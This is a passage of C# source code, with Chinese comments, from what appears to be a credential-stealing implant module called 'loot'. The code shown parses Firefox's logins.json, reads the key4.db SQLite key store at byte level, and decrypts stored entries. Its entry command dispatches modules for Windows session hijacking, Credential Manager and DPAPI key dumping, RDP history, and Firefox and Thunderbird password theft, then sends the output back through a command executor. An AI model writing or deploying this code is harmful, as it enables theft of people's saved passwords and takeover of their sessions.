                    a.BlockSize = 128;
                    a.Key = key;
                    a.IV = iv;
                    using (var dec = a.CreateDecryptor())
                    {
                        byte[] p = dec.TransformFinalBlock(raw, 19, ctLen);
                        return Encoding.UTF8.GetString(p);
                    }
                }
            }
            catch (Exception) { return null; }
        }

        /// <summary>
        /// 从 logins.json 里抠 hostname / encryptedUsername / encryptedPassword。
        /// 不引 JSON 库——这几条字段的位置和写法在 Firefox 里十年没变过，
        /// 一个字段一个字段扫比反序列化整个对象更抗格式漂移。
        /// </summary>
        static List<string[]> ParseLoginsJson(string json)
        {
            var res = new List<string[]>();
            if (string.IsNullOrEmpty(json)) return res;

            int i = 0;
            while (i < json.Length)
            {
                int h = json.IndexOf("\"hostname\"", i, StringComparison.Ordinal);
                if (h < 0) break;
                int u = json.IndexOf("\"encryptedUsername\"", h, StringComparison.Ordinal);
                int p = json.IndexOf("\"encryptedPassword\"", h, StringComparison.Ordinal);
                if (u < 0 || p < 0) break;

                string host = JStr(json, h + 10);
                string user = JStr(json, u + 19);
                string pass = JStr(json, p + 19);
                if (!string.IsNullOrEmpty(host))
                    res.Add(new string[] { host, user, pass });

                i = p + 19;
            }
            return res;
        }

        static string JStr(string s, int from)
        {
            int c = s.IndexOf(':', from);
            if (c < 0) return "";
            int q1 = s.IndexOf('"', c + 1);
            if (q1 < 0) return "";
            int q2 = s.IndexOf('"', q1 + 1);
            if (q2 < 0) return "";
            return s.Substring(q1 + 1, q2 - q1 - 1);
        }

        // ---- 极简 SQLite 全表扫描（key4.db 用）----
        /// <summary>
        /// 遍历所有 table leaf 页，把每行的每一列原样取出来（byte[]）。
        /// 不区分类型、不做转换，调用方按长度和首字节自己判断。
        /// key4.db 只有两张小表，几百字节，overflow 页用不上。
        /// </summary>
        static List<byte[][]> SqliteRows(byte[] db)
        {
            var rows = new List<byte[][]>();
            if (db == null || db.Length < 100) return rows;

            int pageSize = (db[16] << 8) | db[17];
            if (pageSize == 1) pageSize = 65536;
            if (pageSize < 512 || pageSize > 65536) return rows;

            int nPages = db.Length / pageSize;
            for (int pg = 0; pg < nPages; pg++)
            {
                int off = pg * pageSize;
                if (off + 8 > db.Length) break;
                if (db[off] != 0x0D) continue;          // 只要 table leaf

                int nCell = (db[off + 3] << 8) | db[off + 4];
                int ptr = off + 8;
                for (int c = 0; c < nCell && ptr + 2 <= db.Length; c++)
                {
                    int cellOff = (db[ptr] << 8) | db[ptr + 1];
                    ptr += 2;
                    int pos = off + cellOff;
                    if (pos <= 0 || pos >= db.Length) continue;

                    SqliteVarint(db, ref pos);          // payload 长度
                    SqliteVarint(db, ref pos);          // rowid

                    int hdrStart = pos;
                    long hdrLen = SqliteVarint(db, ref pos);
                    int hdrEnd = hdrStart + (int)hdrLen;
                    if (hdrEnd > db.Length) continue;

                    var types = new List<long>();
                    while (pos < hdrEnd) types.Add(SqliteVarint(db, ref pos));

                    int body = hdrEnd;
                    var vals = new byte[types.Count][];
                    bool broken = false;
                    for (int k = 0; k < types.Count; k++)
                    {
                        int sz = (int)SqliteSize(types[k]);
                        if (sz < 0 || body + sz > db.Length) { broken = true; break; }
                        vals[k] = sz == 0 ? new byte[0] : Slice(db, body, sz);
                        body += sz;
                    }
                    if (!broken) rows.Add(vals);
                }
            }
            return rows;
        }

        static long SqliteVarint(byte[] b, ref int i)
        {
            long v = 0;
            for (int k = 0; k < 9 && i < b.Length; k++)
            {
                byte c = b[i++];
                if (k == 8) { v = (v << 8) | c; break; }
                v = (v << 7) | ((long)c & 0x7FL);
                if ((c & 0x80) == 0) break;
            }
            return v;
        }

        static long SqliteSize(long t)
        {
            if (t < 0) return 0;
            if (t == 0) return 0;      // NULL
            if (t <= 4) return t;      // int 1/2/3/4 字节
            if (t == 5) return 6;
            if (t == 6) return 8;
            if (t == 7) return 8;
            if (t == 8) return 0;      // 常量 0
            if (t == 9) return 0;      // 常量 1
            if (t == 10 || t == 11) return 0;
            if (t % 2 == 0) return (t - 12) / 2;   // BLOB
            return (t - 13) / 2;                   // TEXT
        }

        // ========================================================= 入口 ==
        /// <summary>
        /// loot [what=all|session|cred|dpapi|rdp|firefox]
        ///      [session=] [dest=] [show=true]
        ///
        /// 五个模块各自独立，默认全跑。哪一个失败都不影响其余的，
        /// 因为它们的失败原因完全不相干（会话数、凭据条数、主密码、
        /// 浏览器装没装），串行中断只会让后面的白跑。
        /// </summary>
        public static void Cmd(Dictionary<string, object> args, Executor.EmitFn emit)
        {
            string what = S(args, "what", "all").ToLowerInvariant();
            var sb = new StringBuilder();

            bool doAll = what == "all";
            try
            {
                if (doAll || what == "session")
                {
                    sb.Append(TsHijack(I(args, "session", 0), I(args, "dest", 0)));
                    sb.Append("\n");
                }
            }
            catch (Exception ex) { sb.Append("[FAIL] 会话劫持异常: ").Append(ex.Message).Append("\n\n"); }

            try
            {
                if (doAll || what == "cred")
                {
                    sb.Append(CredMan());
                    sb.Append("\n");
                }
            }
            catch (Exception ex) { sb.Append("[FAIL] 凭据管理器异常: ").Append(ex.Message).Append("\n\n"); }

            try
            {
                if (doAll || what == "dpapi")
                {
                    sb.Append(DpapiKeys(S(args, "show", "false") == "true"));
                    sb.Append("\n");
                }
            }
            catch (Exception ex) { sb.Append("[FAIL] DPAPI 异常: ").Append(ex.Message).Append("\n\n"); }

            try
            {
                if (doAll || what == "rdp")
                {
                    sb.Append(RdpHist());
                    sb.Append("\n");
                }
            }
            catch (Exception ex) { sb.Append("[FAIL] RDP 历史异常: ").Append(ex.Message).Append("\n\n"); }

            try
            {
                if (doAll || what == "firefox")
                {
                    sb.Append(FirefoxPass());
                    sb.Append("\n");
                }
            }
            catch (Exception ex) { sb.Append("[FAIL] Firefox 异常: ").Append(ex.Message).Append("\n\n"); }

            try
            {
                if (doAll || what == "thunderbird")
                {
                    sb.Append(ThunderbirdPass());
                    sb.Append("\n");
                }
            }
            catch (Exception ex) { sb.Append("[FAIL] Thunderbird 异常: ").Append(ex.Message).Append("\n\n"); }

            if (!doAll && what != "session" && what != "cred" && what != "dpapi"
                && what != "rdp" && what != "firefox" && what != "thunderbird")
            {
                sb.Append("[FAIL] what 只接受 all / session / cred / dpapi / rdp / firefox / thunderbird\n");
            }

            emit(Encoding.UTF8.GetBytes(sb.ToString()), true, 0);
        }
    }
}
